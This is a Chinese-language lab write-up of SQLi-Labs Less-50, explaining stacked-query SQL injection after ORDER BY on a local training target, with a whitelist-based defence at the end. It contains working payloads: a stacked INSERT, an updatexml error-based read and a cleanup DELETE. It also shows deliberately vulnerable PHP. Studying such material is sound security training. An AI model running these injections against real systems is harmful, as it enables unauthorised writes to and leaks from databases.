# SQLi-Labs Less-50 ORDER BY 堆叠注入 通关笔记

> L48 只能"读"，L50 能"写"。
>
> **因为 `ORDER BY` 后面也能堆叠——只要后台用 `multi_query`。**

---

## 一、这题在干什么

| 项目 | 内容 |
| --- | --- |
| 靶场 | SQLi-Labs |
| 关卡 | Less-50 (ORDER BY - Stacked Query) |
| 地址 | `http://localhost/sqli-labs/Less-50/?sort=1` |
| 参数 | GET `sort` |
| 能力 | **堆叠（增删改）** |

---

## 二、后台代码

```php
$sql = "SELECT * FROM users ORDER BY $id";

if (mysqli_multi_query($con1, $sql)) { ... }
print_r(mysqli_error($con1));
```

**`multi_query` → 支持 `;` 分隔的多条语句。**

---

## 三、我的解题步骤

### 步骤 1：确认能堆叠

```
?sort=1; insert into users(id,username,password) values(91,0x733530,0x733530) -- 
```

> `0x733530` = `s50`

**数据库确认：**

```
id=91, username=s50
```

**实测成功。**

### 步骤 2：清理

```sql
delete from security.users where id=91;
```

### 步骤 3：其他用法

**报错注入也还能用（因为 `mysqli_error` 在）：**

```
?sort=1 and updatexml(1,concat(0x7e,database()),1)
```

**实测：`~security`**

**所以这一关既能"读"也能"写"。**

---

## 四、原理分析

### 4.1 为什么 ORDER BY 也能堆叠

```sql
SELECT * FROM users ORDER BY 1; INSERT INTO users VALUES(...); -- 
```

**`multi_query` 把整串按 `;` 切开，逐条执行。**

**第一条是合法的 `ORDER BY`，第二条是 `INSERT`。**

### 4.2 能力对照

| 手法 | 能读 | 能写 |
| --- | --- | --- |
| union（ORDER BY 不支持） | ❌ | ❌ |
| 报错注入 | ✅ | ❌ |
| 时间盲注 | ✅ | ❌ |
| **堆叠** | ✅（`select`） | ✅（`insert/update/delete`） |

**堆叠是唯一"能写"的。**

---

## 五、踩坑

### 坑 1：以为 ORDER BY 后面不能堆叠

**能——只要 `multi_query`。**

### 坑 2：没验证

**堆叠不回显，要去数据库看。**

### 坑 3：`;` 后没空格

**写 `; insert` 更稳。**

---

## 六、防御

```php
$stmt = $mysqli->prepare("SELECT * FROM users ORDER BY ?");  // 不行！
```

**`ORDER BY` 不能用占位符，只能白名单：**

```php
$allow = ['1','2','3'];
if (!in_array($sort, $allow, true)) $sort = '1';
$sql = "SELECT * FROM users ORDER BY $sort";
```

**外加：数据库账号不给写权限。**

---

## 七、总结

| 要点 | 内容 |
| --- | --- |
| 能力 | 堆叠（增删改）+ 报错注入（读） |
| payload | `?sort=1; insert ... -- ` |
| 验证 | 查数据库 |

**一句话**：

> **`ORDER BY` 后面也能堆叠——`multi_query` 让 `;` 生效。**

---

## 参考

- [sqli-labs GitHub](https://github.com/Audi-1/sqli-labs)
- [PHP: mysqli_multi_query](https://www.php.net/manual/zh/mysqli.multi-query.php)
